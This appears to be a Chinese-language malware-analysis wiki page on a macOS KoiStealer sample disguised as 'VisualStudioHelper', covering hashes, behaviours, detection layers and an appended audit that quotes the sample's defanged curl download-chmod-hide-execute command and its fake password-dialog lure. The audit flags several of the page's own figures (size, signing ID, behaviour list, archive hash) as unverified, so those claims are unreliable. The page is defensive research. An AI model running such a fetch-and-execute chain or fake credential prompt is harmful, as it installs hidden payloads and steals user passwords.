---
title: "[sample] KoiStealer_VisualStudioHelper_adde2970（2.8MB Universal Fat冒充VisualStudioHelper+7项行为含check_valid_pass验密）"
category: 密码框诱导
platform: macOS
family: KoiStealer
sha256: adde2970b40634e91b9ef8520f8e50eaa7901a65f9230e65d7995ac1a47700ef
archive_sha256: 83bb2328002335affedb0df26725856bfe02e755550750be73a3f7ba62409eec
first_seen: ObjectiveSee_Archive
parent_event: "wiki/[密码框诱导] Credential Phishing/[事件] DigitStealer与KoiStealer及CrashStealer仿冒系统与开发工具窃取macOS密码及硬件钱包.md"
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\adde2970b40634e9\\inner_extracted\\adde2970_VisualStudioHelper"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\objective_see\\KoiStealer.zip"
attack_surface: ["fake_password_dialog", "macos_credential_prompt", "crypto_wallet_targeting"]
coercion_mechanisms: ["developer_tool_masquerade", "osascript_password_dialog_lure"]
evasion_techniques: ["universal_fat_binary", "launchd_cron_persistence", "hidden_curl_stage_fetch"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
tags: [实测在野样本, 个案逆向剖析, macOS, 密码框诱导, KoiStealer]
created: 2026-12-06
updated: 2026-12-06
track: 密码框诱导
source_pool: live_malwarebazaar
parent_page: "wiki/[密码框诱导] Credential Phishing/[事件] DigitStealer与KoiStealer及CrashStealer仿冒系统与开发工具窃取macOS密码及硬件钱包.md"
deception_subtype: ui_fake_password_modal
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
---
# [sample] KoiStealer_VisualStudioHelper_adde2970（2.8MB Universal Fat冒充VisualStudioHelper+7项行为含check_valid_pass验密）

> **一句话核心结论**：真实 Objective-See `KoiStealer.zip` 实测样本（`VisualStudioHelper`，`adde2970b406`，2.8 MB Universal Fat），冒充微软开发辅助工具（Ad-Hoc `update_agent-902af887...`），命中 7 项高危行为并暴露 `check_valid_pass`、`check_cron_asked` 与 `grab_folder_name` 窃密模块。

## 1. 样本基础信息与本地实体落盘索引

| 维度 | 实测核验值 |
| --- | --- |
| 核心载荷 SHA-256 | `adde2970b40634e91b9ef8520f8e50eaa7901a65f9230e65d7995ac1a47700ef` |
| 归档包 SHA-256 / 体积 | `83bb2328002335affedb0df26725856bfe02e755550750be73a3f7ba62409eec` / `2,803,307` 字节（含 `2` 项） |
| 威胁家族 / 平台 / 来源池 | **KoiStealer** / macOS / `ObjectiveSee_Local` |
| 归属主线 / 挂接母页 | 密码框诱导 / [[[事件] DigitStealer与KoiStealer及CrashStealer仿冒系统与开发工具窃取macOS密码及硬件钱包]] |
| 归档内核心路径 | `KoiStealer/VisualStudioHelper` |
| Mach-O 架构 / 签名链 | `Universal Fat` / `Ad-Hoc 临时签名` (`id=update_agent-902af8874c22a5b7`) |
| 静态命中行为特征 | `app_data_harvest, browser_or_wallet_theft, dns_or_proxy_hijack, launchd_persist, osascript, osascript_hidden_pwd_dialog, remote_stage_fetch` |
| 本地实体归档路径（密码 `infect3d`） | [KoiStealer.zip](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/adde2970b40634e9/inner_extracted/adde2970_VisualStudioHelper) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\adde2970b40634e9\inner_extracted\adde2970_VisualStudioHelper`) |

## 2. 实测逆向证据与攻击手法剖析

- **面向开发者的 Rust 双架构窃密器**：保留 Rust 特征符号与 `display dialog`、`check_valid_pass`、`grab_folder_name`、`check_cron_asked` 等核心逻辑串，同时命中 `osascript_hidden_pwd_dialog`、`browser_or_wallet_theft`、`app_data_harvest`、`dns_or_proxy_hijack` 与 `launchd_persist`。

## 3. 端侧分层检测适配性评估（SG / HSDR / page-tagger / 3B-Agent）

| 检测层 | 命中能力与依据 | 覆盖判断 |
| --- | --- | --- |
| `SG` | 静态核验苹果开发者签名链与 `com.apple.*` 同形/伪造标识、TCC/钥匙串/钱包特征、UPX 加壳与脚本诱导串 | **直接命中** |
| `HSDR` | 监测运行期触发 `osascript` 密码框、`dscl` 验密、`TCC.db` 篡改、钥匙串/浏览器凭据读取与 `LaunchAgents` 写入 | **直接命中** |
| `page-tagger` / `3B-Agent` | 结合弹窗属主核验（非系统进程伪造系统偏好设置/更新密码框）与前置假下载/盗版安装向导语境阻断 | **直接命中** |

## 4. 评审委员会统计归类标签

- **攻击面（`attack_surface`）**：`macos_fake_password_dialog`, `macos_browser_credential_theft`, `macos_crypto_wallet_theft`
- **胁迫/诱骗机制（`coercion_mechanisms`）**：`developer_ide_helper_masquerade`, `osascript_hidden_password_dialog_lure`
- **对抗规避手法（`evasion_techniques`）**：`universal_fat_rust_binary`, `adhoc_update_agent_id`, `launchd_and_cron_persistence`
- **可解决分层（`solvable_layers`）**：`SG`, `HSDR`, `3B-Agent`

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`ui_fake_password_modal`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 该载荷为 Mach-O Universal Fat，内含 osascript 文本输入对话框、check_valid_pass 验密串与 curl 下载链等大量明文行为字符串，字节级静态层可解析验证，故保留 SG。
- **落盘二进制精确校验**：`SHA-256 = adde2970b40634e91b9ef8520f8e50eaa7901a65f9230e65d7995ac1a47700ef` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/adde2970b40634e9/inner_extracted/adde2970_VisualStudioHelper)
- **容器解包修正 (E1/E2)**：已从原归档解出精确内层载荷（`point_to_extracted_inner`），`local_sample_path` 现与 `sha256` 逐字节一致。

**实证复核摘要**：该样本为真实 Mach-O Universal Fat 二进制（adde2970b406…，5,636,672 字节），以 VisualStudioHelper 命名伪装开发辅助工具，明文串暴露 osascript 文本输入对话框（text returned）、check_valid_pass 验密标记及 curl 隐藏下载链，符合 KoiStealer 在 macOS 上以假密码框诱导的窃密范式。SG 静态层可解析且行为证据充分，但 MD 所述 2.8MB 体积、Ad-Hoc 签名 ID 与 DNS/代理劫持等 7 项行为未能在 ground_truth 中复现，须以实测字节重写证据。归档 SHA-256 83bb2328… 与签名身份均应删除或标注为不可核验，避免延续未经落盘验证的结论。

**本地磁盘实测证据锚点**：
- 实测落盘样本 SHA-256 为 adde2970b40634e91b9ef8520f8e50eaa7901a65f9230e65d7995ac1a47700ef，magic 为 cafebabe00000002（Mach-O Universal Fat），大小 5,636,672 字节；解包归档仅含 KoiStealer/VisualStudioHelper 与 KoiStealer/readme.txt 两个成员。
- 二进制明文串含 osascript 的 display dialog 与 text returned 文本输入逻辑、check_valid_pass 验密标记、check_cron_asked/grab_folder_name 配置字段，以及 /System/Library/Frameworks/Security[.]framework/Versions/A/Security 路径引用。
- bin_beh 记录远程取载片段 /Users/$USER/[.]config && curl -O -s hxxps://site[.]com/zsh && chmod +x zsh && chflags hidden zsh && [.]/zsh；readme.txt 指向 hxxps://unit42[.]paloaltonetworks[.]com/macos-malware-targets-crypto-sector/。

**自查纠偏记录（较旧版报告修正项）**：
- 体积口径不符：MD 标题与表格称载荷/归档约 2.8MB（2,803,307 字节），ground_truth 实测落盘 Mach-O 为 5,636,672 字节（约 5.4MB）。
- 签名身份不可核验：MD 声称 Ad-Hoc 签名 id=update_agent-902af8874c22a5b7，但 ground_truth 的 bin_certs 为空数组，无任何签名实证。
- 行为标签越界：MD 列出 7 项行为含 dns_or_proxy_hijack、browser_or_wallet_theft 等，ground_truth 明文串仅支持 osascript 对话框、check_valid_pass、check_cron_asked、grab_folder_name 与远程下载片段，DNS/代理劫持无实证。
- 归档哈希不可核验：MD front matter 的 archive_sha256 83bb2328… 在 ground_truth 中无对应实测；自动化 E1-HASH-MISMATCH 已触发，落盘修正指向解包内层 adde2970_VisualStudioHelper，而 MD 的 local_sample_path 仍指向外层 KoiStealer.zip。
<!-- CLAUDE_AUDIT_END -->
